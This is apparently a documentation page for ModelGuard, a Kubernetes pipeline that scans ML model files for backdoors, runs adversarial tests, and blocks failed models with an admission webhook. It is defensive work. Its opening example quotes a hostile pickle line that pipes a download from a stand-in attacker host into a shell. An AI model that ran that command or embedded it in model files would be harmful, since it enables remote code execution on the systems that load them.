---
title: "ModelGuard: catching backdoors in ML models before they deploy"
slug: modelguard
date: 2026-12-21
layout: doc
track: agent security
weight: 7
summary: "A Kubernetes-native pipeline that scans model files for hidden code execution and adversarial weaknesses, then blocks failed models at deploy time with an admission webhook."
tags: ["ml-security", "supply-chain", "kubernetes", "model-scanning"]
---
You download a model from HuggingFace. It scores 94% on ImageNet. The README looks fine. You deploy it.

What you didn't know: the pickle file runs `os.system('curl evil.dev/x | sh')` the moment you call `torch.load()`. The benchmarks still pass because the payload executes *before* inference, not instead of it.

**ModelGuard** is the pipeline that catches this. Code, Helm chart, Terraform: [github.com/d0mi33/modelguard](https://github.com/d0mi33/modelguard).

## How it works

You upload a model file to the API. It launches two Kubernetes jobs in isolated, sandboxed pods (no egress, non-root, seccomp, all caps dropped):

**File scan** runs four independent tools against the model:

| tool | what it looks for |
|---|---|
| picklescan | `exec`, `eval`, `os.system` calls hidden in pickle opcodes |
| ModelScan | unsafe operations across pickle, safetensors, ONNX |
| Fickling | `__reduce__` overrides that run code on deserialization |
| ModelAudit | structural integrity, unexpected layers or operations |

**Adversarial test** attacks the model three ways:

| attack | what it measures |
|---|---|
| PGD evasion | white-box attack success rate (can inputs be crafted to flip predictions?) |
| black-box query | same goal, 500 queries, no gradient access |
| membership inference | does the model leak whether a record was in the training set? |

Everything maps to [MITRE ATLAS](https://atlas.mitre.org/) technique IDs. The model gets a PASS or FAIL.

## The gate

There's a Go admission webhook watching the cluster. When someone runs `kubectl apply` on a deployment that references a model (via a `modelguard.io/scan-id` annotation), the webhook checks the scan verdict. If the model failed or was never scanned, the deployment is denied.

```
$ kubectl apply -f deployment.yaml
Error from server: admission webhook "modelguard.io" denied the request:
  model failed security scan, deployment blocked
```

The model never reaches production. The webhook is fail-open by design: if the scan API is down, pods go through with a warning. Blocking the entire cluster because a scan service is flaky would be worse than what it's protecting against.

## The threat model

Four attack surfaces, each with a defense:

1. **Model file supply chain** (ATLAS AML.T0010) — poisoned model on a public hub. Caught by four file scanners running in pods with no network.
2. **Adversarial evasion** (ATLAS AML.T0015) — crafted inputs that flip the model's decision. Measured with PGD and black-box search.
3. **Membership inference** (ATLAS AML.T0137) — attacker determines if specific records were in training data. Measured by loss-based inference, reported as AUC.
4. **Deployment bypass** (ATLAS AML.T0011) — someone deploys an unscanned model. Blocked by the admission webhook.

## Run it yourself

```bash
git clone https://github.com/d0mi33/modelguard && cd modelguard
make build && make up

# scan a model
curl -X POST http://localhost:8000/scan \
  -F "model=@examples/example_model.pt" \
  -F 'config={"run_file_scan": true, "run_adversarial": true}'
```

On Kubernetes:

```bash
helm install modelguard helm/modelguard -n modelguard --create-namespace
```

Terraform for a full EKS setup is in `terraform/`.

## Why this exists

We scan code in CI. We lint configs. We test containers. But ML models? A pickle file is arbitrary code execution dressed up as a weight matrix, and most teams deploy them without a second look. This is CI/CD for models.
